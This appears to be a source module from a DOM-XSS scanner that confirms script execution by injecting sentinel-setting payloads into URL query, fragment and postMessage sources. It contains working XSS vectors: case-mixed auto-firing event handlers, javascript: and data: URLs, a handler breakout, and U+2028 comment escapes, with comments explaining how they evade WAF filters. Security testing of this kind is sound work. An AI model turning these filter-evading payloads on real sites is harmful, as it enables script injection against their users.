'use strict';

/*
 * Execution probe (third pass).
 *
 * Takes findings that already have a confirmed source -> sink flow and tries to
 * prove real JavaScript execution with a harmless, alert-free payload:
 *
 *   - HTML sinks : a bundle of auto-firing, case-mixed handlers
 *                  (<img/src=x/oNeRrOr=...>, <sVg/OnLoAd=...>, <details open ontoggle=...>)
 *   - JS sinks   : "1;top.__dhx=TOKEN"
 *   - handler/url: click the element carrying the injected attribute
 *
 * Payloads avoid the usual WAF/XSS-filter signatures (alert, prompt, confirm,
 * <script>, javascript: is only used for the URL-attribute case). The sentinel
 * is a numeric token stored on `top.__dhx` and read back over CDP. A confirmed
 * sentinel is direct runtime proof that attacker-controlled input executed JS.
 */

const { isDirectSourceKind } = require('./sourcekinds');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const SENTINEL = '__dhx';

/* ---------- sink classification ---------- */

const HTML_SINKS = new Set([
  'innerHTML', 'outerHTML', 'insertAdjacentHTML', 'innerHTML (shadow root)',
  'Range.createContextualFragment', 'document.write', 'document.writeln',
  'iframe.srcdoc', 'setAttribute:srcdoc'
]);
const JS_SINKS = new Set([
  'eval', 'setTimeout', 'setInterval', 'Function', 'script.textContent', 'script.text'
]);

function sinkClass(sink) {
  const s = String(sink || '');
  if (HTML_SINKS.has(s)) return 'html';
  if (JS_SINKS.has(s)) return 'js';
  if (s.indexOf('setAttribute:on') === 0) return 'handler';
  if (s === 'anchor.href' || s === 'setAttribute:href') return 'url';
  if (s === 'script.src') return 'script';
  if (s === 'location.href' || s === 'location.assign' || s === 'location.replace' || s === 'window.open') return 'nav';
  return 'other';
}

/* ---------- payloads ---------- */

function htmlBundle(t) {
  const s = 'top.' + SENTINEL + '=' + t;
  // Spaces (not slashes) between attributes: after an unquoted value a slash
  // becomes part of the value and the handler is never parsed as an attribute.
  // Case-mixed names avoid naive lowercase blacklists; auto-firing events only.
  return '<iMg sRc=x OnErRoR=' + s + '>' +
         '<dEtAiLs oPeN OnToGgLe="' + s + '">' +
         '<iNpUt AuToFoCuS OnFoCuS="' + s + '">';
}

function payloadVariants(cls, token) {
  const t = String(token);
  if (cls === 'html') {
    const raw = htmlBundle(t);
    const b64 = Buffer.from(raw, 'utf8').toString('base64');
    const rev = raw.split('').reverse().join('');
    return [
      { kind: 'html-bundle', value: raw },
      { kind: 'html-base64', value: b64, formEncode: true },
      { kind: 'html-reversed', value: rev }
    ];
  }
  if (cls === 'js') {
    const raw = '1;top.' + SENTINEL + '=' + t;
    const b64 = Buffer.from(raw, 'utf8').toString('base64');
    const rev = raw.split('').reverse().join('');
    return [
      { kind: 'js', value: raw },
      { kind: 'js-base64', value: b64, formEncode: true },
      { kind: 'js-reversed', value: rev }
    ];
  }
  if (cls === 'handler') {
    return [
      { kind: 'handler-direct', value: 'top.' + SENTINEL + '=' + t },
      { kind: 'handler-breakout', value: '1);top.' + SENTINEL + '=' + t + ';//' }
    ];
  }
  if (cls === 'url') return [{ kind: 'javascript-url', value: 'javascript:top.' + SENTINEL + '=' + t }];
  if (cls === 'script') return [{ kind: 'data-script', value: 'data:text/javascript,top.' + SENTINEL + '=' + t }];
  if (cls === 'nav') {
    // A raw location.href sink executes the javascript: URL directly. Demos and
    // real code often build "javascript:void(0)//" + value, where the value is
    // commented out; U+2028/U+2029 are JS line terminators that are not stripped
    // by the URL parser, so they end the // comment and start a new statement.
    return [
      { kind: 'javascript-url', value: 'javascript:top.' + SENTINEL + '=' + t },
      { kind: 'javascript-u2028', value: '\u2028top.' + SENTINEL + '=' + t },
      { kind: 'javascript-u2029', value: '\u2029top.' + SENTINEL + '=' + t },
      { kind: 'javascript-prefixed-u2028', value: 'javascript:void(0)//\u2028top.' + SENTINEL + '=' + t }
    ];
  }
  return [];
}

function escapeReg(s) { return String(s).replace(/[.*+?^${}()|[\]\\]/g, '\\$&'); }

/* ---------- URL building ---------- */

function buildExecUrl(baseUrl, key, kind, variant) {
  let payload = String(variant.value || '');
  if (variant.formEncode) payload = encodeURIComponent(payload);
  try {
    const u = new URL(baseUrl);
    if (kind === 'hash') {
      let h = String(u.hash || '').replace(/^#/, '');
      const parts = h.split('&').filter(Boolean);
      let replaced = false;
      for (let i = 0; i < parts.length; i++) {
        const eq = parts[i].indexOf('=');
        const k = eq < 0 ? parts[i] : parts[i].slice(0, eq);
        if (k === key) { parts[i] = k + '=' + payload; replaced = true; }
      }
      if (!replaced) parts.push(key + '=' + payload);
      u.hash = '#' + parts.join('&');
      // force a document reload; hash-only navigation does not re-run scripts
      u.searchParams.set('__dh_canary', String(Date.now() % 100000));
      return u.href;
    }
    // query: keep other parameters, replace the target key with the raw payload
    const keep = [];
    u.searchParams.forEach((v, k) => {
      if (k === key || k === '__dh_canary') return;
      keep.push(encodeURIComponent(k) + '=' + encodeURIComponent(v));
    });
    keep.push(encodeURIComponent(key) + '=' + payload);
    keep.push('__dh_canary=' + (Date.now() % 100000));
    u.search = '?' + keep.join('&');
    return u.href;
  } catch (e) { return baseUrl; }
}

/* ---------- source selection ---------- */

function sourceEntries(page, key) {
  const out = [];
  for (const s of page.sources.values()) {
    if (s.key === key) out.push(s);
  }
  return out;
}

function candidateFor(page, finding, scan) {
  const cls = sinkClass(finding.sink);
  if (cls === 'other') return null;
  const keys = String(finding.source || '').split(',').map((s) => s.trim()).filter(Boolean);
  for (const key of keys) {
    const infos = sourceEntries(page, key);
    const seeded = scan && scan.keys instanceof Map ? scan.keys.get(key) : null;
    const kinds = infos.map((s) => String(s.kind || ''));
    if (!kinds.length) kinds.push('');

    // The route URL is authoritative for URL keys. URLSearchParams instances
    // built from the hash used to be mislabelled 'query', which sent the
    // execution payload to the query string instead of the fragment.
    const uniq = Array.from(new Set(kinds));
    for (let i = 0; i < uniq.length; i++) {
      let kind = uniq[i];
      if ((kind === 'query' || kind === 'hash' || kind === '') &&
          (seeded === 'query' || seeded === 'hash')) {
        kind = seeded;
      }
      // Only directly user-controlled source kinds may be probed. Cookie,
      // storage, window.name, referrer, router and response values are
      // page-controlled (self-XSS) and must not be tested.
      if (!isDirectSourceKind(kind)) continue;
      if (kind === 'query' || kind === 'hash') return { finding, cls, execKind: kind, key };
      if (kind === 'postmessage') return { finding, cls, execKind: 'postmessage', key };
      if (kind === 'url' && key !== 'pathname') return { finding, cls, execKind: 'query', key: '__dhexec' };
      // path segments cannot be rewritten by a query/hash reload and stay not-tested
    }
  }
  return null;
}

function candidateSig(c, baseUrl) {
  return c.cls + '|' + c.execKind + '|' + c.key + '|' + c.finding.sink + '|' + (baseUrl || '');
}

/* ---------- prober ---------- */

class ExecProber {
  constructor({ collector, cfg, log }) {
    this.collector = collector;
    this.cfg = cfg;
    this.log = log || (() => {});
  }

  async evaluate(page, expression) {
    return this.collector.evaluate(page, expression, { returnByValue: true, userGesture: true });
  }

  async trigger(page, token) {
    const t = String(token);
    const expr = `(function(){var t='${t}';var n=0;var all=document.querySelectorAll('*');` +
      `for(var i=0;i<all.length;i++){var e=all[i];for(var j=0;j<e.attributes.length;j++){var a=e.attributes[j];` +
      `if(((a.name.slice(0,2)==='on')||a.name==='href')&&a.value.indexOf(t)!==-1){try{e.click();n++;}catch(x){}}}}` +
      `return n;})()`;
    try { return await this.evaluate(page, expr); } catch (e) { return 0; }
  }

  async waitSentinel(page, token, timeoutMs, triggerAt) {
    const t0 = Date.now();
    let triggered = false;
    while (Date.now() - t0 < timeoutMs) {
      if (triggerAt && !triggered && Date.now() - t0 >= triggerAt) {
        triggered = true;
        await this.trigger(page, token);
      }
      await sleep(160);
      try {
        const v = await this.evaluate(page, 'top.' + SENTINEL);
        if (String(v) === String(token)) return true;
      } catch (e) { /* context may still be loading */ }
    }
    return false;
  }

  reachedSink(page, token) {
    const t = String(token);
    const rev = t.split('').reverse().join('');
    for (const f of page.flows) {
      const v = String(f.value || '');
      if (v.indexOf(t) !== -1 || v.indexOf(rev) !== -1) return { reached: true, value: v };
    }
    return { reached: false, value: '' };
  }

  sourceRead(page, token) {
    const t = String(token);
    for (const s of page.sources.values()) {
      if (!isDirectSourceKind(s.kind)) continue;
      if (String(s.value || '').indexOf(t) !== -1) return true;
    }
    return false;
  }

  recentCsp(page, since) {
    for (const e of page.cspEvents || []) {
      if (e.at >= since && /content security policy|refused to/i.test(e.text || '')) return e.text;
    }
    return '';
  }

  explain(cand, variant, read, reached, rawReached, csp, encodedHash) {
    if (csp) return { score: 5, text: 'blocked by CSP: ' + String(csp).slice(0, 180) };
    if (encodedHash && !read) return { score: 3, text: 'the browser percent-encoded the URL fragment and the page read it without decoding (raw location.hash); the marker flow is real but markup cannot execute' };
    if (rawReached) {
      if (cand.cls === 'html') return { score: 4, text: 'full HTML payload reached the sink but no handler ran (sanitizer, Trusted Types, or inline handlers blocked)' };
      if (cand.cls === 'js') return { score: 4, text: 'payload reached the JavaScript sink but did not execute (value embedded in a quoted string or invalid syntax)' };
      if (cand.cls === 'handler') return { score: 4, text: 'handler payload reached the DOM but the event did not fire (hidden element or handler removed)' };
      if (cand.cls === 'url') return { score: 4, text: 'javascript: URL reached href but did not execute (navigation blocked or wrong element)' };
      if (cand.cls === 'nav') {
        if (String(cand.finding.sink || '') === 'window.open') {
          return { score: 4, text: 'window.open received the javascript: URL but no execution was observed: the popup was blocked without user activation, or its sentinel ran in the new window and is not visible to the opener' };
        }
        return { score: 4, text: 'javascript: payload reached the navigation sink but did not execute (comment prefix, scheme filter, or CSP)' };
      }
      if (cand.cls === 'script') return { score: 4, text: 'data: script URL reached src but did not execute (CSP or wrong element)' };
      return { score: 4, text: 'payload reached the sink as raw markup/code but no execution occurred' };
    }
    // The sink saw the token, but only encoded/transformed: e.g. raw markup in a
    // URL fragment is percent-encoded by the browser before the page reads it.
    if (reached) return { score: 3, text: 'payload reached the sink only in encoded/transformed form (browser percent-encoding or an app transform); no literal executable markup/code' };
    if (read) return { score: 2, text: 'payload was read by the page but did not reach the sink in this pass (branch not taken)' };
    return { score: 1, text: 'payload was not read back by the page (filter dropped or re-encoded it)' };
  }

  async run(page, scan, candidates, hooks) {
    const cfg = this.cfg;
    const limit = Math.max(1, Number(cfg.execMaxPerRoute || 4));
    const timeout = Math.max(800, Number(cfg.execTimeoutMs || 2600));
    let tested = 0;

    // No canary rewriting during execution: the payload must be the real value.
    try { await this.collector.setCanary(page, []); } catch (e) {}

    const list = candidates.slice(0, limit);
    this.log('exec run: ' + list.map((c) => c.key + '/' + c.cls + '/' + c.execKind).join(', '));
    for (const cand of list) {
      if (!hooks.isCurrent()) { this.log('exec cancelled before start'); return; }
      tested++;
      const token = String(100000 + Math.floor(Math.random() * 899999));
      const variants = payloadVariants(cand.cls, token);
      const result = {
        status: 'not-observed',
        verdict: 'not confirmed',
        method: cand.cls + ' / ' + cand.execKind,
        key: cand.key,
        execKind: cand.execKind,
        token,
        attempts: [],
        reason: '',
        payload: '',
        sentinel: SENTINEL,
        at: new Date().toISOString()
      };

      try { await this.evaluate(page, 'window.' + SENTINEL + '=0'); } catch (e) {}
      try { await this.evaluate(page, 'window.name=window.name||""'); } catch (e) {}

      let best = { score: -1, text: '' };
      for (const variant of variants) {
        if (!hooks.isCurrent()) { this.log('exec cancelled during variants'); return; }
        const started = Date.now();
        const url = cand.execKind === 'query' || cand.execKind === 'hash'
          ? buildExecUrl(scan.baseUrl, cand.key, cand.execKind, variant)
          : scan.baseUrl;

        try {
          page.execNavUntil = Date.now() + 4000;
          await this.collector.navigate(page, url);
        } catch (e) {
          result.reason = 'navigation failed: ' + e.message;
          continue;
        }

        await sleep(350);
        if (cand.execKind === 'postmessage') {
          try { await this.evaluate(page, 'window.postMessage(' + JSON.stringify(variant.value) + ',"*")'); } catch (e) {}
        }

        const triggerAt = (cand.cls === 'handler' || cand.cls === 'url') ? 450 : 0;
        let ok = await this.waitSentinel(page, token, timeout, triggerAt);
        let reached = this.reachedSink(page, token);
        const read = this.sourceRead(page, token);
        const rawReached = reached.reached && String(reached.value || '').indexOf(variant.value.slice(0, Math.min(24, variant.value.length))) !== -1;
        // Second-order sinks (fetch -> JSON -> innerHTML) can insert the raw
        // payload near the end of the window; the handler may fire just after.
        // Give a short grace period only when the raw payload already reached
        // the sink, so normal negative cases keep their timing.
        if (!ok && rawReached) {
          ok = await this.waitSentinel(page, token, 1800, 0);
          if (ok) reached = this.reachedSink(page, token);
        }
        const csp = this.recentCsp(page, started);
        let encodedHash = false;
        if (cand.execKind === 'hash' && !read) {
          try {
            const href = await this.evaluate(page, 'String(location.href||"")');
            if (typeof href === 'string' && /%3C/i.test(href)) encodedHash = true;
          } catch (e) {}
        }

        result.attempts.push({
          kind: variant.kind,
          url,
          confirmed: ok,
          sourceRead: read,
          reachedSink: reached.reached,
          rawPayloadInSink: rawReached,
          csp: csp || '',
          hashEncoded: encodedHash
        });
        if (!result.payload) result.payload = variant.value;

        if (ok) {
          result.status = 'confirmed';
          result.verdict = 'JavaScript execution CONFIRMED (sentinel observed at runtime)';
          result.reason = '';
          result.reachedSink = true;
          result.payload = variant.value;
          break;
        }

        // keep the most informative failure across variants (a later base64 or
        // reversed attempt must not hide that the raw payload did reach the sink)
        const exp = this.explain(cand, variant, read, reached.reached, rawReached, csp, encodedHash);
        if (exp.score > best.score) best = exp;
      }

      if (result.status !== 'confirmed' && best.text) result.reason = best.text;
      if (!result.attempts.length) result.status = 'not-tested';

      hooks.update(cand.finding, result);
      try { await this.evaluate(page, 'window.' + SENTINEL + '=0'); } catch (e) {}
    }

    // restore the user's page
    if (hooks.isCurrent()) {
      try {
        page.execNavUntil = Date.now() + 4000;
        await this.collector.navigate(page, scan.baseUrl);
        await sleep(500);
      } catch (e) {}
    }
    return { tested };
  }
}

module.exports = { ExecProber, candidateFor, candidateSig, sinkClass };
